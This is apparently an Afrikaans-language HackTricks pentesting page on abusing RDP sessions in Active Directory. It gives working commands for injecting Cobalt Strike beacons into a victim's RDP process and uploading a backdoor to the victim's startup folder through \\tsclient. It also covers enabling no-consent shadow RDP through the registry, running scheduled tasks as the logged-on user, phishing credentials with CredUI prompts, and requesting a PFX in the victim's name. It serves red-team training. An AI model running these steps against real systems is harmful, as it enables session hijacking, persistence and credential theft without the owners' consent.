# <span class="translation-source-anchor" id="rdp-sessions-abuse"></span>Misbruik van RDP-sessies

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="rdp-process-injection"></span>RDP-prosesinspuiting

As die **eksterne groep** **RDP-toegang** het tot ’n **rekenaar** in die huidige domein, kan ’n aanvaller wat daardie rekenaar kompromitteer, wag totdat ’n lid van die groep koppel.

Sodra die gebruiker via RDP koppel, kan die **aanvaller na daardie gebruiker se sessie oorskakel** en die gebruiker se toestemmings in die eksterne domein misbruik.

```bash
# Supposing the group "External Users" has RDP access in the current domain
## Find which computers they can access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

Kyk na **ander maniere om sessies met ander nutsmiddels te steel** [**op hierdie bladsy.**](../../network-services-pentesting/pentesting-rdp.md#session-stealing)

## <span class="translation-source-anchor" id="cross-session-authentication-relay"></span>Verifikasie-aflos tussen sessies

’n **Aktiewe konsole- of RDP-sessie** wat aan ’n gebruiker van ’n ander domein behoort, is ook ’n leidraad wanneer jy ’n dop met laer voorregte op dieselfde gasheer het. DCOM-aktivering tussen sessies kan veroorsaak dat ’n geskikte COM-bediener in daardie interaktiewe sessie verifieer, en nutsmiddels soos RemotePotato0 of KrbRelay kan daardie verifikasie vaslê of aflos. Die aangemelde gebruiker hoef nie ’n domeinadministrateur te wees nie: ’n noukeurig afgebakende gidsreg, soos toestemming om ’n gMSA-bestuurde wagwoord te lees, kan genoeg wees om verder te beweeg.<sup>[[6]](#references)[[7]](#references)[[9]](#references)</sup>

Begin met die sessie-ID en identiteit uit `query user`, `qwinsta` of die bestaande winPEAS-sessie-inventaris. Beskou dit as **kandidate**, nie as bewys van ’n aflosroete nie. Die COM-klas, sy nabootsings- en verifikasievlakke, sessietoeganklikheid, brandmuur-/OXID-roetering, beskerming van die teikenprotokol en die aangemelde hoofgebruiker se effektiewe regte speel almal ’n rol. KrbRelay dokumenteer voorbeelde van LDAP-, HTTP-, SMB- en NTLM-aflos tussen sessies, maar hierdie roetes hang af van die weergawe en konfigurasie. LDAP-kanaalbinding is nog ’n versperring aan die teikenkant vir aflos. Die RemotePotato0-projek meld spesifiek dat die oorspronklike RPC-na-LDAP-ontginningscenario in 2022 reggestel is; moenie aflei dat LDAP-aflos sal slaag bloot omdat ’n sessie sigbaar is nie.<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)</sup>

## RDPInception

As ’n gebruiker via **RDP by ’n masjien aanmeld** waar ’n **aanvaller** **wag** vir hom, sal die aanvaller ’n **beacon in die gebruiker se RDP-sessie kan inspuit** , en as die **slagoffer sy skyf gekoppel het** toe hy via RDP aangemeld het, **kan die aanvaller toegang daartoe kry**.

In hierdie geval kan jy bloot die **slagoffer** se **oorspronklike rekenaar** **kompromitteer** deur ’n **agterdeur** in die **opstartgids** te skryf.

```bash
# Wait til someone logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local

# There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP.
## \\tsclient\c is the C: drive on the origin machine of the RDP session
beacon> ls \\tsclient\c

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     02/10/2021 04:11:30   $Recycle.Bin
          dir     02/10/2021 03:23:44   Boot
          dir     02/20/2021 10:15:23   Config.Msi
          dir     10/18/2016 01:59:39   Documents and Settings
          [...]

# Upload backdoor to startup folder
beacon> cd \\tsclient\c\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
beacon> upload C:\Payloads\pivot.exe
```

## <span class="translation-source-anchor" id="shadow-rdp"></span>RDP-skaduering

As jy **plaaslike administrateur** is op ’n gasheer waar die slagoffer reeds ’n **aktiewe RDP-sessie** het, kan jy dalk **daardie werkskerm bekyk of beheer sonder om die wagwoord te steel of LSASS uit te stort**.<sup>[[1]](#references)</sup>

Dit hang af van die **skadu-beleid vir Remote Desktop Services** wat hier gestoor is:<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```text
HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services\Shadow
```

Interessante waardes:

- `0`: Disabled
- `1`: `EnableInputNotify` (beheer; gebruiker se goedkeuring word vereis)
- `2`: `EnableInputNoNotify` (beheer; **geen gebruikergoedkeuring nie**)
- `3`: `EnableNoInputNotify` (slegs-kyk, gebruikergoedkeuring vereis)
- `4`: `EnableNoInputNoNotify` (slegs-kyk, **geen gebruikergoedkeuring**)

```cmd
:: Check the policy
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow

:: Enable interaction without consent
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f

:: Enumerate sessions and shadow the target one
quser /server:<HOST>
mstsc /v:<HOST> /shadow:<SESSION_ID> /control /noconsentprompt /prompt
```

Dit is veral nuttig wanneer ’n bevoorregte gebruiker wat via RDP gekoppel is, ’n ontsluitte lessenaar, KeePass-sessie, MMC-konsole, blaaiersessie of administrateursdop oop laat.

## <span class="translation-source-anchor" id="scheduled-tasks-as-logged-on-user"></span>Geskeduleerde take as aangemelde gebruiker

As jy **plaaslike administrateur** is en die teikengebruiker **tans aangemeld is**, kan Taakskeduleerder kode **as daardie gebruiker sonder hul wagwoord** laat begin.<sup>[[1]](#references)</sup><sup>[[4]](#references)</sup>

Dit verander die slagoffer se bestaande aanmeldingsessie in ’n uitvoeringsmeganisme:

```cmd
schtasks /create /S <HOST> /RU "<DOMAIN\\user>" /SC ONCE /ST 00:00 /TN "Updater" /TR "cmd.exe /c whoami > C:\\Windows\\Temp\\whoami.txt"
schtasks /run /S <HOST> /TN "Updater"
```

Notes:

- As die gebruiker **nie aangemeld is nie**, vereis Windows gewoonlik die wagwoord om ’n taak te skep wat as daardie gebruiker loop.
- As die gebruiker **aangemeld is**, kan die taak die bestaande aanmeldingskonteks hergebruik.
- Dit is ’n praktiese manier om GUI-aksies uit te voer of binaries binne die slagoffer se sessie te begin sonder om aan LSASS te raak.

## <span class="translation-source-anchor" id="credui-prompt-abuse-from-the-victim-session"></span>Misbruik van CredUI-aanwysing vanuit die slagoffer se sessie

Sodra jy **binne die slagoffer se interaktiewe werkskerm** kan uitvoer (byvoorbeeld via **Shadow RDP** of **’n geskeduleerde taak wat as daardie gebruiker loop**), kan jy ’n **egte Windows-aanmeldingsaanwysing** met CredUI-API’s vertoon en geloofsbriewe wat die slagoffer invoer, insamel.<sup>[[1]](#references)</sup>

Relevante API’s:

- `CredUIPromptForWindowsCredentials`
- `CredUnPackAuthenticationBuffer`

Tipiese verloop:

1. Begin ’n binêre lêer in die slagoffer se sessie.
2. Vertoon ’n domeinverifikasie-aanwysing wat by die huidige domein se handelsmerk pas.
3. Pak die teruggestuurde verifikasiebuffer uit.
4. Valideer die verskafte geloofsbriewe en hou opsioneel aan om te vra totdat geldige geloofsbriewe ingevoer word.

Dit is nuttig vir **uitvissing op die gasheer** omdat die aansporing deur standaard Windows-API’s weergegee word in plaas van ’n vals HTML-vorm.

## <span class="translation-source-anchor" id="requesting-a-pfx-in-the-victim-context"></span>Versoek ’n PFX in die slagoffer se konteks

Dieselfde **geskeduleerde-taak-as-gebruiker** -meganisme kan gebruik word om ’n **sertifikaat/PFX as die aangemelde slagoffer** aan te vra. Daardie sertifikaat kan later vir **AD-verifikasie** as daardie gebruiker gebruik word, wat wagwoorddiefstal heeltemal vermy.<sup>[[1]](#references)</sup><sup>[[5]](#references)</sup>

Hoëvlak-vloeiproses:

1. Verkry **plaaslike administrateurregte** op ’n gasheer waarop die slagoffer aangemeld is.
2. Voer inskrywings-/uitvoerlogika as die slagoffer uit met ’n **geskeduleerde taak**.
3. Voer die resulterende **PFX** uit.
4. Gebruik die PFX vir PKINIT-/sertifikaatgebaseerde AD-verifikasie.

Sien die AD CS-bladsye vir opvolgmisbruik:

{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [SensePost - Van plat netwerke tot geslote domeine met vlakmodelle](https://sensepost.com/blog/2026/from-flat-networks-to-locked-up-domains-with-tiering-models/)
- [2] [Microsoft Learn – `mstsc`-skaduwerksessie-opsies](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/mstsc)
- [3] [NetExec - Shadow RDP-inpropversoek #465](https://github.com/Pennyw0rth/NetExec/pull/465)
- [4] [NetExec - schtask_as-module](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/schtask_as.py)
- [5] [NetExec - PFX-aanvraag via geskeduleerde taak, PR #908](https://github.com/Pennyw0rth/NetExec/pull/908)
- [6] [RemotePotato0 - DCOM-aktivering oor sessies heen en huidige beperkings](https://github.com/antonioCoco/RemotePotato0)
- [7] [KrbRelay - voorbeelde van aflos oor sessies heen en CLSID-vereistes](https://github.com/cube0x0/KrbRelay)
- [8] [Microsoft - query session-opdrag](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/query-session)
- [9] [Microsoft - ms-DS-GroupMSAMembership-kenmerk](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [10] [Microsoft - LDAP-kanaalbinding en beskerming teen aflos](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)

{{#include ../../banners/hacktricks-training.md}}
